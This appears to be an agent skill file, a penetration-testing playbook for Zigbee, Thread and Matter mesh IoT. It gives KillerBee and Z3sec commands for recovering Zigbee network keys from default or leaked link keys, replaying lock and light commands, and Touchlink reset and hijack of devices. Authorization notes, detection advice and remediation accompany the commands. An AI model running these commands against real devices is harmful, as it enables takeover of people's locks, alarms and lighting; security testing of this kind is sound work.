---
name: godmode-zigbee-thread-matter
description: "802.15.4 mesh IoT offensive testing across Zigbee, Thread, and Matter: capture/analysis with KillerBee (zbdump/zbreplay/zbstumbler/zbdsniff) and a CC2531/ApiMote/RZUSBstick/nRF radio, Zigbee network-key recovery (sniffing the key transport encrypted under the leaked ZLL/Trust-Center link key, zbdsniff), Touchlink commissioning abuse with Z3sec (reset/identify/steal-network-key/hijack ZLL bulbs), ZCL command injection and replay, and the hardened DTLS EC-JPAKE (Thread) and PASE/CASE SPAKE2+ (Matter) commissioning models with their realistic weak points (onboarding-passcode/QR exposure, install-code handling, downgrade to legacy Zigbee). Load when assessing a Zigbee/Thread/Matter device, hub, or mesh, sniffing 802.15.4, or testing commissioning security."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "802.15.4 mesh IoT (Zigbee / Thread / Matter)"
severity: high
difficulty: advanced
triggers:
  - "zigbee hacking"
  - "802.15.4"
  - "killerbee"
  - "touchlink attack"
  - "z3sec"
  - "zigbee network key"
  - "thread commissioning"
  - "matter security"
  - "zcl injection"
tags:
  - zigbee
  - thread
  - matter
  - 802-15-4
  - iot
  - mesh
mitre:
  - T1557
  - T1040
  - T1200
cwe:
  - CWE-321
  - CWE-294
  - CWE-287
owasp:
  - "WSTG-CRYP-01"
tools:
  - killerbee
  - z3sec
  - wireshark
  - scapy-radio
  - cc2531
  - apimote
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-z-wave
  - godmode-bluetooth-ble
authorization: required
sources:
  - title: "KillerBee — 802.15.4/Zigbee security research framework (River Loop Security)"
    url: "https://github.com/riverloopsec/killerbee"
    kind: tool
  - title: "Z3sec — Touchlink/ZLL commissioning attack toolkit"
    url: "https://github.com/IoTsec/Z3sec"
    kind: tool
  - title: "Insecure to the Touch: Attacking ZigBee 3.0 via Touchlink Commissioning (WiSec 2017, Morgner et al.)"
    url: "https://www.wim.uni-mannheim.de/media/Lehrstuehle/wim/ths/STAFF/mueller.christian/wisec2017_touchlink.pdf"
    date: "2017-07"
    kind: research
  - title: "All Your Bulbs Are Belong to Us: ZLL/Touchlink security (arXiv 1608.03732)"
    url: "https://arxiv.org/abs/1608.03732"
    date: "2016-08"
    kind: research
  - title: "Thread 1.3 specification / commissioning (Thread Group)"
    url: "https://www.threadgroup.org/ThreadSpec"
    kind: standard
  - title: "Matter specification & security (Connectivity Standards Alliance)"
    url: "https://csa-iot.org/all-solutions/matter/"
    kind: standard
  - title: "Zigbee ZLL global link key disclosure (background)"
    url: "https://www.cs1.tf.fau.de/research/human-factors-in-security-and-privacy-group/zigbee-security-research/"
    kind: research
  - title: "NVD — CVE-2023-2626 (OpenThread Border Router authentication bypass / frame forgery)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-2626"
    date: "2023-05"
    kind: cve
  - title: "NVD — CVE-2024-3017 (Silicon Labs multiprotocol gateway OTBR DoS)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-3017"
    date: "2024-06"
    kind: cve
  - title: "NVD — CVE-2025-56361 (Matter SDK Level Control reachable assertion / DoS)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-56361"
    date: "2026-07-14"
    kind: cve
  - title: "Matter SDK / chip-tool (Connected Home over IP)"
    url: "https://github.com/project-chip/connectedhomeip"
    kind: tool
  - title: "OpenThread MeshCoP secure transport (DTLS with ECJPAKE_WITH_AES_128_CCM_8)"
    url: "https://github.com/openthread/openthread/blob/main/src/core/meshcop/secure_transport.cpp"
    kind: tool
  - title: "CVE-2025-36939 record (OpenThread MLE DoS, Google Nest Wifi)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-36939"
    date: "2026-08-24"
    kind: cve
  - title: "connectedhomeip issue 38619 (CVE-2025-56361 Level Control assertion)"
    url: "https://github.com/project-chip/connectedhomeip/issues/38619"
    kind: advisory
---

# Zigbee / Thread / Matter — 802.15.4 Mesh IoT Testing

These three share the 802.15.4 radio but diverge sharply on security. **Zigbee** (especially ZLL/Touchlink and legacy key transport) is the soft target: its commissioning historically leaks the network key. **Thread** (IPv6/6LoWPAN mesh) and **Matter** (application layer over Thread or Wi-Fi) were designed post-Zigbee and use modern commissioning (DTLS EC-JPAKE, SPAKE2+ PASE/CASE) — so against them the realistic wins are commissioning-credential exposure, downgrade, and implementation bugs, not protocol-level key theft. Knowing which stack you face decides the whole approach.

> **Authorization:** Sniffing and especially injecting/commissioning on 802.15.4 affects real devices (locks, alarms, lighting) and the 2.4 GHz band shared by Wi-Fi/BLE and bystanders. Touchlink reset/hijack can factory-reset or steal devices. Test only within a written, authorized scope, ideally RF-isolated. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Identify the stack**: Zigbee (ZCL/ZDO, PAN ID, channel 11–26), Thread (6LoWPAN/IPv6, MLE, Commissioner), or Matter (PASE/CASE, fabric). Scan 802.15.4 channels to find the network.
2. **Zigbee path**: sniff for a **key transport** during (re)joining; recover the network key (encrypted under the leaked ZLL global or default Trust-Center link key) with `zbdsniff`. Then decrypt all traffic and inject ZCL commands.
3. **Touchlink path (ZLL)**: use Z3sec to scan, identify, factory-reset, steal the network key, or hijack ZLL devices from well beyond the intended ~0.2 m proximity.
4. **Thread/Matter path**: attack **commissioning credentials** (onboarding passcode/QR/NFC, install codes), look for **downgrade** to legacy Zigbee, and fuzz implementations; the mesh crypto itself (AES-CCM*, SPAKE2+) is strong.
5. **Inject/replay** ZCL commands (on/off, lock/unlock, level) once keyed.
6. **Prove impact safely** (toggle one benign device, show decrypted PCAP) and report.

---

## Reconnaissance & Capture (KillerBee)

```bash
# List attached 802.15.4 radios (CC2531, ApiMote, RZUSBstick, nRF, etc.)
zbid
# Scan all channels (11–26) for active PANs
zbstumbler                               # beacons: PAN ID, channel, stack profile
# Capture on a channel to a pcap
zbdump -c 15 -w capture.pcap             # channel 15, write pcap for Wireshark
# Replay a captured frame
zbreplay -c 15 -r capture.pcap -R 5      # resend frame(s) 5x (test replay)
```

Open the PCAP in **Wireshark** (native Zigbee/802.15.4 dissectors). Identify: PAN ID, extended PAN ID, channel, device roles (coordinator/router/end-device), and whether traffic is APS-encrypted.

Hardware notes: CC2531 (cheap, firmware-flashable), **ApiMote** (purpose-built for KillerBee, good injection), RZUSBstick, and nRF52 boards all work; injection quality varies — ApiMote is the reliable injector.

---

## Zigbee — Network-Key Recovery & Injection

### The core weakness

Zigbee encrypts traffic with the **network key (AES-128-CCM\*)**. The problem is **how that key is distributed**: when a device joins, the Trust Center sends the network key in a **key-transport APS command**, encrypted under a **link key**. Two historically catastrophic cases:

- **Default/well-known Trust-Center link key**: `ZigBeeAlliance09` (ASCII) was the default pre-install link key used by countless Home Automation devices — anyone who sniffs the join can decrypt the key transport.
- **ZLL global link key**: the Zigbee Light Link global key leaked publicly (2015) and **cannot be rotated**, so any ZLL/Touchlink key transport is decryptable.

### Recover the network key

```bash
# Force a rejoin (power-cycle the device, or de-authenticate), capture the join,
# then extract the network key from the key-transport frame:
zbdump -c 15 -w join.pcap                 # capture during (re)join
zbdsniff join.pcap                        # tries default/known link keys, prints NWK key
# (Wireshark can also decrypt once you supply the link key under
#  Preferences -> Protocols -> ZigBee -> pre-configured keys)
```

Once you hold the network key, load it into Wireshark/KillerBee to **decrypt all mesh traffic** and to **forge valid APS/ZCL frames**.

### ZCL command injection & replay

```bash
# With the network key, craft and inject a ZCL command (e.g., On/Off cluster)
# using KillerBee's zbwireshark/zbscapy or scapy-radio + the dot15d4/zigbee layers.
# Replay a captured legitimate command (no freshness -> re-executes):
zbreplay -c 15 -r lock_unlock.pcap -R 1
```

Zigbee APS has a frame counter, but many implementations don't reject replays robustly, and once you have the network key you can produce fresh, valid frames outright. Target clusters: **On/Off**, **Level Control**, **Door Lock**, **IAS Zone** (alarms).

---

## Touchlink / ZLL Commissioning Abuse (Z3sec)

Touchlink (ZLL commissioning) authenticates by **physical proximity (~0.2 m)**, using **unencrypted inter-PAN frames**, and transports the network key under the **leaked ZLL global key**. Researchers extended the attack range to **30 m+ (even ~130 m passive key capture)**, making it war-drivable.

```bash
# Z3sec (depends on KillerBee + a compatible radio)
# scan for Touchlink-capable (ZLL) devices on a channel
python3 z3sec_touchlink scan -c 11
# identify / blink a specific device (proves control)
python3 z3sec_touchlink identify -c 11 --target <addr>
# factory-reset a device out of its network (DoS / takeover prep)
python3 z3sec_touchlink reset -c 11 --target <addr>
# steal the network key via Touchlink (ZLL global key decrypts transport)
python3 z3sec_touchlink update -c 11 --target <addr>   # scan-request -> key material
# hijack: move a device onto an attacker-controlled network/channel
```

(Exact subcommands vary by Z3sec version — run `--help`.) Effects: remote **factory reset** (knock lights/devices off a home network), **network-key theft**, and **device hijack** onto your PAN — all from across a wall. Affects products certified for **Zigbee 3.0** that enable optional Touchlink.

---

## Thread & Matter — modern commissioning (harder)

Thread and Matter deliberately fixed Zigbee's key-distribution flaws. Realistic attack surface:

### Thread (6LoWPAN / IPv6 mesh)

- **Commissioning** (MeshCoP) runs over **DTLS with the EC-JPAKE cipher suite** (`TLS_ECJPAKE_WITH_AES_128_CCM_8`): a Commissioner authenticates to the Border Agent with the **PSKc** (derived from the commissioning passphrase), and a Joiner authenticates with its **PSKd** joining credential (the device's printed code). The network uses AES-CCM* at the MAC. Passive sniffing yields nothing without the credential.
- **Weak points**: a **weak/guessable commissioning passphrase** (EC-JPAKE is only as strong as the secret behind it), **exposed PSKc / network credentials** in companion-app traffic or backups, an **out-of-band Commissioner** (e.g., a phone) that can be impersonated if the border-router auth is weak, and **implementation bugs** in border routers / OpenThread. Capture on 802.15.4 to confirm encryption and look for MLE/commissioner traffic, then pivot to the IP layer (the mesh carries real IPv6 — treat it like a network segment).

### Matter (over Thread or Wi-Fi)

- **Onboarding** uses **PASE** (Passcode-Authenticated Session Establishment via **SPAKE2+**) during commissioning, then **CASE** (Certificate-Authenticated Session, mutual X.509) for operational sessions. Devices join a **Fabric** with an operational certificate.
- **Weak points**: the **setup passcode / QR / NFC onboarding payload** is the crown jewel — if you can read the QR/label or sniff it from a phone/app, you can commission or impersonate; **passcode space** is limited (the manual pairing code is small — SPAKE2+ resists online guessing but a leaked/observed code is game over); **multi-admin / fabric** abuse if commissioning windows are left open; and **downgrade** to a bridged legacy Zigbee/BLE path with weaker security. The BLE commissioning transport (Matter-over-BLE) is itself attackable (see `godmode-bluetooth-ble`).
- Protocol crypto (SPAKE2+, CASE) is strong — don't expect to break it; go after credentials, open commissioning windows, bridges, and implementation flaws.

---

## Command Arsenal

Curated subset below. The **exhaustive set** — the hardware→capability map, full KillerBee suite (zbid/zbstumbler/zbdump/zbreplay/zbdsniff/zbwireshark), Wireshark key config, Z3sec Touchlink subcommands, Thread capture + `ot-ctl`/pyspinel, and Matter `chip-tool` commissioning — is in [`arsenal.md`](arsenal.md). **Injection hardware matters: use an ApiMote (or verified firmware), not a sniff-only CC2531.**

```bash
# --- find the network + capture ---
zbid ; zbstumbler                                 # radios; then beacons -> PAN ID/channel/profile
zbdump -c 15 -w join.pcap                          # capture (channel 15) incl. a (re)join

# --- Zigbee: recover the network key from the join key-transport ---
zbdsniff join.pcap                                 # tries ZigBeeAlliance09 + leaked ZLL keys -> NWK key
#   then load the NWK key in Wireshark (Protocols -> ZigBee) to decrypt + forge ZCL/APS

# --- inject / replay a BENIGN ZCL command to a LAB node (never a production lock) ---
zbreplay -c 15 -r benign_toggle.pcap -R 1          # On/Off 0x0006, Level 0x0008, Door Lock 0x0101

# --- Touchlink / ZLL (Z3sec) ---
python3 z3sec_touchlink scan -c 11                           # discover ZLL devices
python3 z3sec_touchlink identify -c 11 --target <addr>       # blink = safe control PoC
python3 z3sec_touchlink update -c 11 --target <addr>         # steal NWK key via leaked ZLL key

# --- Thread / Matter commissioning ---
ot-ctl                                             # OpenThread CLI: scan/dataset/commissioner
chip-tool pairing code <node-id> <setup-payload>   # Matter commission with QR/manual code (lab fabric)
```

**Required hardware:** KillerBee sniff/inject → **ApiMote** (reliable injector), CC2531 (cheap, often sniff-only), RZUSBstick, or **nRF52840** (also BLE/Thread); Thread 802.15.4 capture → nRF52840 sniffer fw → Wireshark; Matter → `chip-tool` + a Thread border router or Wi-Fi.

## Bypass Playbook & OPSEC

The stack decides whether a protocol-level win exists; the **full mapping** — default/leaked Zigbee link keys, Touchlink proximity bypass (30 m+), replay/mixed-class injection, Thread credential-not-crypto (CVE-2023-2626), Matter setup-code/commissioning-window/bridge paths (CVE-2025-56361) — is in [`bypasses.md`](bypasses.md). Headline:

| Control | Defeated? | Your move |
|---|---|---|
| **Zigbee default TC key `ZigBeeAlliance09`** | **Yes** | sniff join → `zbdsniff` → NWK key → decrypt/forge |
| **ZLL global link key** | **Yes (unrotatable)** | any Touchlink key transport decryptable; `z3sec update` steals NWK key |
| **Touchlink ~0.2 m proximity** | **Yes** | higher TX/antenna → 30 m+; war-drivable through walls |
| **Thread AES-CCM* / DTLS EC-JPAKE** | not the crypto | weak PSKc, exposed credential, border-router bugs (CVE-2023-2626) |
| **Matter SPAKE2+/CASE** | not the crypto | read/sniff setup QR/passcode, open commissioning window, legacy bridge |

**OPSEC:** Touchlink `reset`/`hijack` is destructive (factory-reset/steal) — use `identify`/`scan` for PoC on production; you must catch the join for key recovery; Touchlink/injection/commissioning transmit on 2.4 GHz (regulated, disrupts Wi-Fi/BLE/bystanders — get it in writing); safe-PoC ceiling is a benign lab-device toggle + a decrypted PCAP.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-07 | **CVE-2025-56361** — Matter SDK (connectedhomeip) Level Control reachable assertion | Matter SDK 1.3–1.4 devices | **DoS**: a MoveToLevel followed by a conflicting write to OperationMode (Pump Configuration and Control cluster) trips the `minLevel < currentLevel` invariant and aborts the device. The CVE text says no authentication is needed, but CISA's ADP score is AV:A/PR:L (a session on the fabric); treat it as needing fabric access until shown otherwise. Mitigate: restrict fabric to trusted commissioners, disable open commissioning windows, segment Matter/Thread. Verify affected builds |
| 2024-06 | **CVE-2024-3017** — Silicon Labs multiprotocol gateway OTBR DoS | SiLabs multiprotocol gateway / RCP | corrupt buffer pointer on the radio co-processor crashes the OpenThread Border Router process (CWE-125) |
| 2023-05 | **CVE-2023-2626** — OpenThread Border Router auth bypass | OTBR (incl. Google Nest) | static-key mode let an **unauthenticated node forge radio frames** → inject arbitrary IPv6 into the Thread net; mitigated via auto-update on affected Nest devices |
| 2017 | **Touchlink key theft / reset / hijack** | Zigbee 3.0 (ZLL) devices with Touchlink enabled | Z3sec; range extended to 30m+ (≈130 m passive); ZLL global key leaked & unrotatable |
| ongoing | **Default TC link key (`ZigBeeAlliance09`) key transport** | legacy HA Zigbee devices | sniff join → `zbdsniff` → network key → full decrypt/inject |
| ongoing | **ZCL command replay/injection** | keyed Zigbee meshes (locks/alarms/lights) | On/Off (0x0006), Level (0x0008), Door Lock (0x0101), IAS Zone (0x0500) clusters |
| ongoing | **Matter/Thread commissioning-credential exposure** | Matter/Thread onboarding (QR/passcode/PSKc) | go after the setup code, open commissioning windows, bridges — not the crypto |

Verify any specific Matter/Thread/OpenThread CVE number and affected firmware against the vendor/CSA/Thread Group advisory — do not cite from memory. Several OpenThread DoS CVEs (e.g. MLE/NAT64/TCP handlers) are published on an ongoing basis; check the OpenThread security policy for the current list.

## Proving Impact (Safe PoC)

- **Zigbee**: show `zbdsniff` recovering the network key from a captured join, and a decrypted PCAP of real traffic. Inject a single **benign** ZCL command (toggle a lab light's On/Off) — not a production lock.
- **Touchlink**: use `identify` (blink) to prove control, not `reset`/`hijack` against production devices.
- **Matter/Thread**: demonstrate reading an onboarding QR/passcode or an open commissioning window, or a decrypt only where you legitimately hold the credential; do not commission a device out of a production fabric.
- Record channel, PAN ID, and exact frames so the test is bounded and reproducible.

## Detection / Defender View

- **RF/802.15.4 monitoring**: IoT security sensors flag **inter-PAN Touchlink scan/identify/reset frames** (no legitimate reason for them at range), unexpected **rejoins / key-transport** events, and injected ZCL commands from unknown short addresses.
- **Mesh anomalies**: devices factory-resetting or disappearing (Touchlink reset), a device appearing on a new PAN (hijack), APS frame-counter anomalies, and traffic decryptable under default/leaked keys.
- **Thread/Matter**: border-router logs of unexpected commissioner sessions, commissioning windows left open, and failed PASE/CASE attempts; Matter controllers log fabric/admin changes.
- **Hunt**: correlate a lighting/lock device rejoin with a prior inter-PAN scan burst; alert on any traffic encrypted with the ZLL global or `ZigBeeAlliance09` keys.

## Remediation

- **Disable Touchlink** commissioning where not needed; use **install codes / unique pre-configured link keys** instead of the default `ZigBeeAlliance09`; require authenticated, device-unique link keys (Zigbee 3.0 install-code joining).
- **Rotate the network key** periodically and after any suspected compromise; use APS-layer encryption and enforce frame-counter freshness.
- **Prefer Thread/Matter** for new deployments; keep **setup passcodes/QR codes physically protected**, close **commissioning windows** promptly, and use strong commissioning credentials (PSKc).
- **Harden bridges**: a Matter bridge to legacy Zigbee/BLE inherits their weaknesses — segment and monitor them.
- **Patch border-router / SoC firmware** (OpenThread and vendor stacks); deploy an 802.15.4/IoT WIDS.

## Engagement Cheatsheet

```bash
# 1. find the network
zbid; zbstumbler
# 2. capture a (re)join and recover the Zigbee network key
zbdump -c 15 -w join.pcap && zbdsniff join.pcap
# 3. decrypt in Wireshark (load NWK key); inject/replay a benign ZCL command
zbreplay -c 15 -r benign_toggle.pcap -R 1
# 4. Touchlink recon/control (ZLL)
python3 z3sec_touchlink scan -c 11 ; python3 z3sec_touchlink identify -c 11 --target <addr>
# 5. Thread/Matter: capture 802.15.4, then target onboarding codes / commissioning windows
```

## Pitfalls & OPSEC

- **Injection hardware matters**: many CC2531 firmwares sniff but inject poorly — use an **ApiMote** (or verified firmware) for reliable TX/Touchlink.
- **You must catch the join**: the network-key transport only appears at (re)join — if the mesh is stable, you may need to force a rejoin (which is disruptive and noisy).
- **Touchlink reset/hijack is destructive** — it factory-resets or steals devices; use `identify`/`scan` for PoC, not `reset`, on anything production.
- **Thread/Matter crypto is strong** — don't try to brute SPAKE2+/EC-JPAKE; go after credentials and implementation flaws.
- **2.4 GHz contention**: Wi-Fi/BLE on overlapping channels cause dropped captures; pick a quiet 802.15.4 channel and retry.
- **Legality**: Touchlink, injection, and commissioning transmit — regulated; confirm RF/legal scope before any active step.

## Key References

- CWE-321 (hard-coded/leaked crypto key), CWE-294 (capture-replay), CWE-287 (improper authentication); ATT&CK T1557 (AiTM), T1040 (Network Sniffing), T1200 (Hardware Additions).
- KillerBee — https://github.com/riverloopsec/killerbee ; Z3sec — https://github.com/IoTsec/Z3sec
- Touchlink research — https://www.wim.uni-mannheim.de/media/Lehrstuehle/wim/ths/STAFF/mueller.christian/wisec2017_touchlink.pdf ; "All Your Bulbs" — https://arxiv.org/abs/1608.03732
- Thread spec — https://www.threadgroup.org/ThreadSpec ; Matter — https://csa-iot.org/all-solutions/matter/
- OpenThread / ot-ctl — https://github.com/openthread/openthread ; Matter SDK / chip-tool — https://github.com/project-chip/connectedhomeip
- CVEs: CVE-2023-2626 (OTBR auth bypass), CVE-2024-3017 (OTBR DoS), CVE-2025-56361 (Matter SDK DoS), CVE-2025-36939 (OpenThread MLE DoS, Google Nest Wifi) — verify affected firmware on the vendor/CSA/Thread Group advisory.
- Full command arsenal: [`arsenal.md`](arsenal.md) · Defense bypass & OPSEC: [`bypasses.md`](bypasses.md)
- OpenThread MeshCoP secure transport (DTLS with ECJPAKE_WITH_AES_128_CCM_8) — https://github.com/openthread/openthread/blob/main/src/core/meshcop/secure_transport.cpp
- CVE-2025-36939 record (OpenThread MLE DoS, Google Nest Wifi) — https://www.cve.org/CVERecord?id=CVE-2025-36939
- connectedhomeip issue 38619 (CVE-2025-56361 Level Control assertion) — https://github.com/project-chip/connectedhomeip/issues/38619
